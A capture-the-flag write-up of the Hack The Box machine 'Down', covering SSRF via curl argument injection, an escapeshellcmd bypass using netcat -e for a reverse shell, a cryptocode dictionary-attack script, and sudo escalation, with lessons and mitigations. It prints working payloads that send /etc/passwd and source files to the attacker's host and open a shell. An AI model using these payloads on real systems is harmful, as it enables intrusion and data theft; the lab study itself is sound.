# Down

| | |
|---|---|
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release / Retired** | 2025-06-17 |
| **Date solved** | 2026-12-15 |
| **IP** | `10.129.234.87` |

## Summary

Down is an Easy-rated Linux machine featuring a web application that checks whether a user-supplied URL is "down" by issuing a server-side request to it. The application is vulnerable to Server-Side Request Forgery (SSRF), which is exploited using `curl`'s `--data-urlencode @<file>` syntax to read local files from the target, including application source code and system files such as `/etc/passwd`.

Reading the application's source code reveals a hidden "Expert Mode" feature that performs a raw TCP connectivity check using `netcat`. Although the `port` parameter is filtered with `escapeshellcmd()` to block typical command-injection characters, `netcat`'s own `-e` execute flag can still be smuggled into the parameter, giving a reverse shell as `www-data`.

Local enumeration uncovers an encrypted password manager database (`pswm`) belonging to the user `aleks`, protected with the `cryptocode` Python library. A custom dictionary-attack script using `rockyou.txt` recovers the encryption password, which decrypts the store and reveals `aleks`'s credentials. These credentials are valid both for switching user via `su` and, since `aleks` has unrestricted `sudo` rights, for escalating directly to `root`.

**Attack chain:** Nmap scan → "Is it down?" URL-checker web app on port 80 → SSRF via `curl --data-urlencode @<file>` → leak of `/etc/passwd` and Apache vhost config → source code disclosure of `/var/www/html/index.php` → discovery of hidden `expertmode=tcp` feature → command-filter bypass using `netcat -e` → reverse shell as `www-data` → discovery of encrypted `pswm` password store for `aleks` → custom `cryptocode` dictionary attack with rockyou.txt → recovered credentials → `su aleks` → `sudo su` to `root`.

## Tools used

- Nmap
- Netcat
- Curl
- Burp Suite (Repeater)
- Python3 (custom `cryptocode` cracking script)
- RockYou wordlist

## Enumeration

### Port scan

Full TCP port scan with service and default script detection:

```bash
nmap -sC -sV -p- -T4 -oN nmapscans/down_machine 10.129.234.87
```

Notable results:

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | OpenSSH 8.9 | |
| 80 | HTTP | Apache 2.4.52 | Hosts the "Is it down?" checker web app |

### Service enumeration

The website on port 80 accepts a URL as input and checks whether it is reachable, most likely by issuing a server-side GET request to it.

To confirm this, a Netcat listener was started on the attacking machine:

```bash
nc -lvnp 4444
```

Submitting `http://10.10.14.75:4444` as the target URL triggered a connection back to the listener, which captured the request headers — including a `User-Agent` of `curl/7.81.0`, confirming the backend uses `curl` to perform the check.

Further testing confirmed the application accepts multiple schemes:

- `https://academy.hackthebox.com/app/dashboard` — confirmed HTTPS support
- `ftp://127.0.0.1` — confirmed arbitrary schemes are accepted, not just HTTP/HTTPS

## Foothold

### Vulnerability

Since the backend uses `curl`, its [manpage](https://curl.se/docs/manpage.html) was reviewed for useful features. Two were identified as relevant:

- **Globbing** — tested with `http://127.0.0.1{,}`, which caused the app to fetch and render its own HTML twice, confirming globbing/parameter expansion was active server-side.
- **`--data-urlencode @<file>`** — a `curl` feature that can read a local file and URL-encode its contents as POST data, which can be abused for local file disclosure if the backend passes user input unsafely into a `curl` command line.

### Exploitation

With a Netcat listener running on port 80 of the attacking machine, the following payload was submitted to exfiltrate `/etc/passwd`:

```bash
curl -s http://10.129.234.87/index.php --data-urlencode "url=http://10.10.14.75 --data-urlencode @/etc/passwd"
```

The listener received a URL-encoded copy of `/etc/passwd`. Formatting the output and filtering for UID 1000:

```bash
cat down_credentials | grep 1000
```

identified `aleks` as the primary non-root user.

The same technique was used to pull the Apache virtual host configuration:

```bash
curl -s http://10.129.234.87/index.php --data-urlencode "url=http://10.10.14.75 --data-urlencode @/etc/apache2/sites-enabled/000-default.conf"
```

This revealed the `DocumentRoot` as `/var/www/html`, allowing the application's own source code to be retrieved:

```bash
curl -s http://10.129.234.87/index.php --data-urlencode "url=http://10.10.14.75 --data-urlencode @/var/www/html/index.php"
```

Reviewing the leaked `index.php` revealed a hidden feature gated behind:

```php
if (isset($_GET['expertmode']) && $_GET['expertmode'] === 'tcp')
```

Accessing the page with `?expertmode=tcp` exposed a second function that takes an IP and port and uses `netcat` to test TCP connectivity.

Intercepting the request in Burp Suite showed parameters `ip=10.10.14.75&port=80`. Attempting command injection via `port=80;whoami` failed, as the source code passes input through PHP's `escapeshellcmd()`, which escapes shell metacharacters such as `;`.

Since `netcat` itself supports a `-e` flag to execute a program, this was smuggled into the `port` parameter instead of relying on shell metacharacters, bypassing the filter:

```text
ip=10.10.14.75&port=80+-e+/bin/bash
```

Sending this (URL-encoded) via Burp Repeater triggered a reverse shell to the attacker's Netcat listener as `www-data`.

The shell was upgraded to a full PTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

The user flag was located in `www-data`'s accessible directory.

## Privilege escalation: user

Enumeration of `/home/aleks` revealed an encrypted password store:

```text
/home/aleks/.local/share/pswm/pswm
```

The file was exfiltrated via Netcat.

**Attacking machine:**

```bash
nc -lvnp 5555 > pswm.txt
```

**Compromised machine:**

```bash
nc 10.10.14.75 5555 < pswm
```

Research identified the encryption as being performed by the Python `cryptocode` library. A custom dictionary-attack script was written to brute-force the encryption password using `rockyou.txt`:

```python
import cryptocode
import gzip
import os

encrypted_file = "pswm.txt"
wordlist = "/usr/share/wordlists/rockyou.txt"

with open(encrypted_file, "r") as f:
    encrypted = f.read().strip()

if not os.path.exists(wordlist):
    wordlist = wordlist + ".gz"
    opener = gzip.open
else:
    opener = open

print("[*] Starting dictionary attack...")
print("[*] Wordlist:", wordlist)

attempts = 0

with opener(wordlist, "rt", encoding="utf-8", errors="ignore") as f:
    for password in f:
        password = password.rstrip("\r\n")
        if not password:
            continue
        attempts += 1
        result = cryptocode.decrypt(encrypted, password)
        if result is not False and result is not None:
            print("\n[+] Possible password found!")
            print("[+] Password:", password)
            print("[+] Decrypted content:", result)
            break
        if attempts % 10000 == 0:
            print(f"[*] Tried {attempts} passwords...")
    else:
        print("\n[-] No matching password found.")

print("[*] Attempts:", attempts)
```

The script recovered the decryption password `flower`, which in turn decrypted the store to reveal a second credential: `1uY3w22uc-Wr{xNHR~+E`.

From `www-data`, `su aleks` was attempted:

- Password `flower` — failed
- Password `1uY3w22uc-Wr{xNHR~+E` — succeeded

This provided access as `aleks` and the user flag.

## Privilege escalation: root

With a shell as `aleks`, `sudo su` was attempted using the same password, and succeeded immediately — indicating `aleks` had unrestricted (or NOPASSWD-equivalent) `sudo` rights.

This provided a root shell and access to the root flag.

## Lessons learned

- Any backend feature that performs a GET/HTTP check on user-supplied input is a strong SSRF candidate and should be tested with alternate schemes, local addresses, and `curl`-specific features.
- `curl`'s `--data-urlencode @<file>` option can be abused for local file disclosure when user input flows unsafely into a constructed `curl` command.
- Leaked source code is often the fastest route to discovering hidden or undocumented application functionality (e.g. "expert mode" style debug features).
- Shell-metacharacter filters like `escapeshellcmd()` do not prevent abuse of a binary's own built-in flags (e.g. `netcat -e`) — filtering must consider the full capability of the invoked program, not just shell syntax.
- Local password managers and credential stores are high-value targets during post-exploitation enumeration, even when "encrypted."
- Weak or guessable passwords undermine even properly implemented encryption schemes, as shown by the successful dictionary attack.
- Unrestricted `sudo` access for a compromised user account results in immediate full compromise of the host.

## Mitigations

- Never pass user-controlled input directly into shell commands or `curl` invocations, even via a wrapper function; use strict allow-lists and input validation for any server-side request functionality.
- Disable or remove debug/"expert mode" functionality before deploying to production.
- Do not rely solely on `escapeshellcmd()`/`escapeshellarg()` to sanitize input passed to command-line tools that have their own execute-style flags (e.g. `netcat -e`); prefer disabling such flags or using safer alternatives (e.g. `ncat` without `--exec`, or avoiding shelling out to `netcat` entirely).
- Avoid storing credential/password-manager databases where they can be accessed by other local users; apply strict file permissions.
- Enforce strong, unique passphrases for local encryption schemes such as those used by `cryptocode`.
- Apply the principle of least privilege: avoid granting broad or passwordless `sudo` access to standard user accounts.

## References

- [curl manpage](https://curl.se/docs/manpage.html)

*Flags intentionally omitted.*
